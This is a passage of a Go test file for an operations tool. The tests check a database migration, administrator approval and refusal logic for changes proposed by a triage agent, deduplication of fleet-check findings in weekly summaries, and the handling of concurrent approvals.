		`INSERT INTO members(id,sign_in_email_address,name,role) VALUES('m1','admin@example.com','Admin','administrator')`,
		`INSERT INTO triage_agent_internet_access(id,internet_access,changed_at,changed_by) VALUES(1,'listed_hosts_only',1,'setup')`,
	)
	// Upgrade step-by-step to format 9 ONLY, then seed linked rows across all
	// tables that reference triage_agent_runs / triage_agent_requests.
	db, err := sql.Open("sqlite", filepath.Join(dir, "mmhotline.db"))
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < 8; i++ { // format 1 -> 9 (8 upgrades)
		tx, err := db.Begin()
		if err != nil {
			t.Fatal(err)
		}
		if err := databaseFormatUpgrades[i](tx); err != nil {
			tx.Rollback()
			t.Fatalf("upgrade to format %d: %v", i+2, err)
		}
		if _, err := tx.Exec(`PRAGMA user_version=` + string(rune('0'+i+2))); err != nil {
			tx.Rollback()
			t.Fatal(err)
		}
		if err := tx.Commit(); err != nil {
			t.Fatal(err)
		}
	}
	seedStmts := []string{
		`PRAGMA foreign_keys=ON`,
		`INSERT INTO triage_agent_runs(id,purpose,coding_agent,credential_type,state,started_at,started_by,ended_at,end_cause) VALUES('run-9','triage_session','codex','api_key','finished',100,'MMHotline',110,'ended_on_its_own')`,
		`INSERT INTO triage_agent_requests(run_id,request_id,kind,playbook,inventory,requested_at,outcome,message,answered_at) VALUES('run-9','0000000000000001','playbook_run','playbooks/every_server.yml','production',101,'waits_for_a_person','waiting',102)`,
		`INSERT INTO triage_agent_run_steps(run_id,sequence,occurred_at,kind,text) VALUES('run-9',1,101,'message','Checking status')`,
		`INSERT INTO triage_agent_playbook_runs_waiting_for_a_person(id,run_id,request_id,triage_session_id,incident_id,playbook,inventory,commit_id,playbook_text,mmx_explain_output,action_kinds,rule,approvals_needed,warning_wait_minutes,state,judged_at,state_changed_at) VALUES('ap-1','run-9','0000000000000001','','','playbooks/every_server.yml','production','aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa','name: x','{}','','get_permission_then_act',1,0,'open',101,101)`,
		`INSERT INTO weekly_reports(id,schedule_slot,period_start,period_end,created_at,triggered_by,title,full_text,short_text,facts_text,written_by,triage_run_id) VALUES('wr-1','2026-12-07T09:00:00Z',1,100,100,'scheduled','Summary','Full','Short','Facts','triage_agent','run-9')`,
	}
	for _, stmt := range seedStmts {
		if _, err := db.Exec(stmt); err != nil {
			t.Fatalf("seed format 9 (%s): %v", stmt, err)
		}
	}
	if err := db.Close(); err != nil {
		t.Fatal(err)
	}

	// Open upgrades format 9 -> 10 with full foreign_key_check verification.
	store, err := Open(dir)
	if err != nil {
		t.Fatalf("Open format 9->10 failed: %v", err)
	}
	defer store.Close()

	if got := databaseFormat(t, store.db); got != currentDatabaseFormat() {
		t.Fatalf("format = %d, want %d", got, currentDatabaseFormat())
	}
	var stepText, apPlaybook, wrTitle string
	if err := store.db.QueryRow(`SELECT text FROM triage_agent_run_steps WHERE run_id='run-9' AND sequence=1`).Scan(&stepText); err != nil || stepText != "Checking status" {
		t.Fatalf("step lost: %q %v", stepText, err)
	}
	if err := store.db.QueryRow(`SELECT playbook FROM triage_agent_playbook_runs_waiting_for_a_person WHERE id='ap-1'`).Scan(&apPlaybook); err != nil || apPlaybook != "playbooks/every_server.yml" {
		t.Fatalf("approval lost: %q %v", apPlaybook, err)
	}
	if err := store.db.QueryRow(`SELECT title FROM weekly_reports WHERE id='wr-1'`).Scan(&wrTitle); err != nil || wrTitle != "Summary" {
		t.Fatalf("weekly report lost: %q %v", wrTitle, err)
	}

	// Upgraded tables accept 'proposal_prep', 'propose_change', and agent_proposals rows.
	if _, err := store.db.Exec(`INSERT INTO triage_agent_runs(id,purpose,coding_agent,credential_type,state,started_at,started_by) VALUES('run-10','proposal_prep','codex','api_key','running',200,'MMHotline')`); err != nil {
		t.Fatalf("insert proposal_prep failed: %v", err)
	}
	if _, err := store.db.Exec(`INSERT INTO triage_agent_requests(run_id,request_id,kind,requested_at) VALUES('run-10','0000000000000002','propose_change',201)`); err != nil {
		t.Fatalf("insert propose_change failed: %v", err)
	}
	if _, err := store.db.Exec(`INSERT INTO agent_proposals(id,proposal_key,title,summary,recommendation,status,created_at) VALUES('p-1','k-1','Title','Summary','approve','open',202)`); err != nil {
		t.Fatalf("insert agent_proposals failed: %v", err)
	}
}

func TestProposalRefusesApplyWhenUnreviewedCommitWaitsOnOrigin(t *testing.T) {
	parallelStartingProcesses(t)
	a := foundationApp(t)
	repoDir, baseCommit := setupProposalTestRepo(t, a)
	a.proposalMMXValidate = func(context.Context, string) error { return nil }
	payload := []byte("codex 0.172.0 bytes")
	payloadHash := testBytesSHA256(payload)
	a.proposalHTTPClient = func(string) *http.Client {
		return &http.Client{
			Transport: staticTransport{fn: func(req *http.Request) (*http.Response, error) {
				return &http.Response{StatusCode: http.StatusOK, Body: io.NopCloser(bytes.NewReader(payload)), Request: req}, nil
			}},
		}
	}
	bundle := buildProposalBranchBundle(t, repoDir, baseCommit, "proposal/codex-unreviewed", func(agentDir string) {
		updated := strings.ReplaceAll(sampleProposalMMXSettings, "0.171.0", "0.172.0")
		updated = strings.ReplaceAll(updated, strings.Repeat("a", 64), payloadHash)
		if err := os.WriteFile(filepath.Join(agentDir, "mmx_project_settings.yml"), []byte(updated), 0o644); err != nil {
			t.Fatal(err)
		}
		testGit(t, agentDir, "add", "mmx_project_settings.yml")
		testGit(t, agentDir, "commit", "--quiet", "-m", "Update Codex")
	})
	activeRun := &triageAgentActiveRun{
		id:      "run-unreviewed",
		purpose: "proposal_prep",
		ctx:     t.Context(),
		request: triageagent.Request{SystemsRepositoryBaseCommitID: baseCommit},
	}
	ans := a.decideProposeChange(activeRun, "0000000000000020", triageagent.AgentRequest{
		Kind:                   triageagent.ProposeChangeRequest,
		ProposalKey:            "software_finding:codex:0.172.0:unrev",
		ProposalTitle:          "Update Codex",
		ProposalSummary:        "Routine update.",
		ProposalRecommendation: "approve",
		ProposalBranch:         "proposal/codex-unreviewed",
	}, bundle)
	if ans.Outcome != triageagent.ReportRecorded {
		t.Fatalf("expected proposal recorded, got %+v", ans)
	}

	// Push an unsigned/unreviewed commit onto origin before admin approves.
	commitInCopy(t, a, "unsigned", "README.md")

	adminMember := addPerson(t, a, "unrev-admin@example.com", "Admin", RoleAdministrator)
	admin := Principal{SignInEmailAddress: adminMember.SignInEmailAddress}
	openList, _, _ := a.Proposals(t.Context(), admin)
	if _, err := a.ApproveProposal(t.Context(), admin, openList[0].ID); err != nil {
		t.Fatal(err)
	}
	if err := a.DriveApprovedProposals(t.Context()); err != nil {
		t.Fatal(err)
	}
	a.proposals.wg.Wait()

	got, err := a.ProposalByID(t.Context(), admin, openList[0].ID)
	if err != nil {
		t.Fatal(err)
	}
	if got.Status != proposalStatusFailed || !strings.Contains(got.ApplyError, "unreviewed commits wait on origin") {
		t.Fatalf("expected unreviewed commits refusal, got status=%s err=%q", got.Status, got.ApplyError)
	}
}

func makeFleetNodeWithAttention(name string, attention ...fleetViewAttention) fleetViewNode {
	n := fleetViewNode{Name: name, ExitCode: 1}
	n.Report = &struct {
		AlertSeverityWhenThisNodeGoesSilent string `json:"alert_severity_when_this_node_goes_silent"`
		Summary                             struct {
			Attention []fleetViewAttention `json:"attention"`
		} `json:"summary"`
	}{}
	n.Report.Summary.Attention = attention
	return n
}

func TestProposalFleetCheckSuppressionOnlySuppressesExactCheck(t *testing.T) {
	t.Parallel()
	now := time.Date(2026, 12, 14, 9, 0, 0, 0, time.UTC)
	firstSince := time.Date(2026, 12, 10, 3, 0, 0, 0, time.UTC)
	laterSince := time.Date(2026, 12, 14, 3, 0, 0, 0, time.UTC)
	dbData := systemSummaryDBData{
		TeamName:             "Test Team",
		TimeZone:             time.UTC,
		PeriodDays:           7,
		PeriodStart:          now.AddDate(0, 0, -7),
		PeriodEnd:            now,
		CoveredFleetCheckIDs: map[string]bool{canonicalFleetCheckID("app01", fleetRebootCheckName, firstSince): true},
	}
	// Case 1: app01 ONLY has security_updates/no_reboot_waits at firstSince (covered) -> no duplicate "Server needs attention: app01".
	extOnlyReboot := systemSummaryExternalData{
		HasFleetView: true,
		FleetView: fleetView{
			Nodes: []fleetViewNode{
				makeFleetNodeWithAttention("app01", fleetViewAttention{Check: fleetRebootCheckName, WhatIsChecked: "No reboot waits", Since: firstSince}),
			},
		},
	}
	_, facts1 := renderSystemSummaryFacts(dbData, extOnlyReboot, "https://ops.example.com")
	if strings.Contains(facts1, "Server needs attention: app01") {
		t.Fatalf("covered reboot check should not emit duplicate Server needs attention line:\n%s", facts1)
	}

	// Case 2: A NEW reboot occurrence (laterSince) on app01 MUST NOT be suppressed by firstSince!
	extNewReboot := systemSummaryExternalData{
		HasFleetView: true,
		FleetView: fleetView{
			Nodes: []fleetViewNode{
				makeFleetNodeWithAttention("app01", fleetViewAttention{Check: fleetRebootCheckName, WhatIsChecked: "No reboot waits", Since: laterSince}),
			},
		},
	}
	_, factsNew := renderSystemSummaryFacts(dbData, extNewReboot, "https://ops.example.com")
	if !strings.Contains(factsNew, "Server needs attention: app01 (No reboot waits)") {
		t.Fatalf("new reboot occurrence must not be suppressed by an older finding ID:\n%s", factsNew)
	}

	// Case 3: app01 has reboot (covered) AND disk space (uncovered) -> app01 STILL appears with disk space!
	extMixed := systemSummaryExternalData{
		HasFleetView: true,
		FleetView: fleetView{
			Nodes: []fleetViewNode{
				makeFleetNodeWithAttention("app01",
					fleetViewAttention{Check: fleetRebootCheckName, WhatIsChecked: "No reboot waits", Since: firstSince},
					fleetViewAttention{Check: "disk/free_space", WhatIsChecked: "Disk free space", Since: firstSince},
				),
			},
		},
	}
	_, facts2 := renderSystemSummaryFacts(dbData, extMixed, "https://ops.example.com")
	if !strings.Contains(facts2, "Server needs attention: app01 (Disk free space)") {
		t.Fatalf("uncovered disk check on app01 must still appear in facts:\n%s", facts2)
	}

	// Case 4: In DB reads, an APPLIED reboot proposal MUST NOT suppress a still-active
	// live fleet_check (e.g. if reboot_servers_after_updates skipped a single-server
	// pool outside its maintenance window), and >10 open proposals emit an overflow link.
	a := foundationApp(t)
	fid := canonicalFleetCheckID("app01", fleetRebootCheckName, firstSince)
	if err := a.Store.WithTransaction(t.Context(), func(tx *sql.Tx) error {
		if _, err := tx.Exec(`INSERT INTO agent_proposals(id,proposal_key,finding_id,title,summary,recommendation,status,created_at) VALUES(?,?,?,?,?,?,?,?)`,
			NewID(), "reboot:app01:applied", fid, "Reboot app01", "Summary", "approve", proposalStatusApplied, now.Unix()); err != nil {
			return err
		}
		for i := range 12 {
			if _, err := tx.Exec(`INSERT INTO agent_proposals(id,proposal_key,title,summary,recommendation,status,created_at) VALUES(?,?,?,?,?,?,?)`,
				NewID(), "open:k:"+string(rune('a'+i)), "Open proposal", "Summary", "approve", proposalStatusOpen, now.Unix()+int64(i)); err != nil {
				return err
			}
		}
		readData, err := readSystemSummaryDBData(t.Context(), tx, now, 7)
		if err != nil {
			return err
		}
		if readData.CoveredFleetCheckIDs[fid] {
			t.Fatalf("applied reboot proposal must NOT suppress still-active fleet_check %q", fid)
		}
		if readData.OpenProposalsCount != 12 || len(readData.OpenProposals) != 10 {
			t.Fatalf("expected 12 total / 10 shown open proposals, got %d / %d", readData.OpenProposalsCount, len(readData.OpenProposals))
		}
		_, overflowFacts := renderSystemSummaryFacts(readData, extOnlyReboot, "https://ops.example.com")
		if !strings.Contains(overflowFacts, "2 recommendations more ready for 1-click approval: https://ops.example.com/approvals") {
			t.Fatalf("expected overflow recommendations line with /approvals link:\n%s", overflowFacts)
		}
		if !strings.Contains(overflowFacts, "Server needs attention: app01 (No reboot waits)") {
			t.Fatalf("expected still-active reboot check to remain visible after applied proposal:\n%s", overflowFacts)
		}
		return nil
	}); err != nil {
		t.Fatal(err)
	}
}

func TestProposalConcurrentApprovalsSerializeCleanly(t *testing.T) {
	parallelStartingProcesses(t)
	a := foundationApp(t)
	repoDir, baseCommit := setupProposalTestRepo(t, a)
	fakeMMXDir := t.TempDir()
	fakeMMXPath := filepath.Join(fakeMMXDir, "mmx")
	if err := os.WriteFile(fakeMMXPath, []byte("#!/bin/sh\nsleep 0.2\necho ok\nexit 0\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	a.triageAgent.mmxSearchPath = fakeMMXDir

	bundle1 := buildProposalBranchBundle(t, repoDir, baseCommit, "proposal/note-1", func(agentDir string) {
		if err := os.WriteFile(filepath.Join(agentDir, "triage_agent_notes/note1.md"), []byte("note 1\n"), 0o644); err != nil {
			t.Fatal(err)
		}
		testGit(t, agentDir, "add", "triage_agent_notes/note1.md")
		testGit(t, agentDir, "commit", "--quiet", "-m", "Add note 1")
	})
	bundle2 := buildProposalBranchBundle(t, repoDir, baseCommit, "proposal/note-2", func(agentDir string) {
		if err := os.WriteFile(filepath.Join(agentDir, "triage_agent_notes/note2.md"), []byte("note 2\n"), 0o644); err != nil {
			t.Fatal(err)
		}
		testGit(t, agentDir, "add", "triage_agent_notes/note2.md")
		testGit(t, agentDir, "commit", "--quiet", "-m", "Add note 2")
	})
	activeRun := &triageAgentActiveRun{
		id:      "run-concurrent",
		purpose: "proposal_prep",
		ctx:     t.Context(),
		request: triageagent.Request{SystemsRepositoryBaseCommitID: baseCommit},
	}
	for i, spec := range []struct {
		key, branch string
		bundle      []byte
	}{
		{"concurrent:1", "proposal/note-1", bundle1},
		{"concurrent:2", "proposal/note-2", bundle2},
	} {
		ans := a.decideProposeChange(activeRun, "000000000000003"+string(rune('0'+i)), triageagent.AgentRequest{
			Kind:                   triageagent.ProposeChangeRequest,
			ProposalKey:            spec.key,
			ProposalTitle:          "Concurrent " + spec.key,
			ProposalSummary:        "Summary.",
			ProposalRecommendation: "approve",
			ProposalBranch:         spec.branch,
			Playbook:               "playbooks/every_server.yml",
			Inventory:              "production",
		}, spec.bundle)
		if ans.Outcome != triageagent.ReportRecorded {
			t.Fatalf("propose %s failed: %+v", spec.key, ans)
		}
	}
	adminMember := addPerson(t, a, "conc-admin@example.com", "Admin", RoleAdministrator)
	admin := Principal{SignInEmailAddress: adminMember.SignInEmailAddress}
	openList, _, _ := a.Proposals(t.Context(), admin)
	if len(openList) != 2 {
		t.Fatalf("expected 2 open proposals, got %d", len(openList))
	}
	for _, prop := range openList {
		if _, err := a.ApproveProposal(t.Context(), admin, prop.ID); err != nil {
			t.Fatal(err)
		}
	}
	if err := a.DriveApprovedProposals(t.Context()); err != nil {
		t.Fatal(err)
	}
	a.proposals.wg.Wait()
	for _, prop := range openList {
		got, err := a.ProposalByID(t.Context(), admin, prop.ID)
		if err != nil {
			t.Fatal(err)
		}
		if got.Status != proposalStatusApplied {
			t.Fatalf("proposal %s failed under concurrent approval: status=%s err=%q", prop.ProposalKey, got.Status, got.ApplyError)
		}
	}
}

func TestProposalPrepPromptDiscoversActualInventory(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	invDir := filepath.Join(dir, "inventories")
	if err := os.MkdirAll(invDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(invDir, "servers.yml"), []byte("nodes: {}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	invs := availableProposalInventories(dir)
	if len(invs) != 1 || invs[0] != "servers" {
		t.Fatalf("expected [servers], got %v", invs)
	}
	prompt := buildProposalPrepPrompt([]actionableProposalItem{{FindingID: "software_finding:1234567890ab", Kind: "software_finding", Summary: "Codex update"}}, invs)
	if !strings.Contains(prompt, "--inventory servers") || strings.Contains(prompt, "--inventory production") {
		t.Fatalf("prompt did not use discovered inventory 'servers':\n%s", prompt)
	}
}
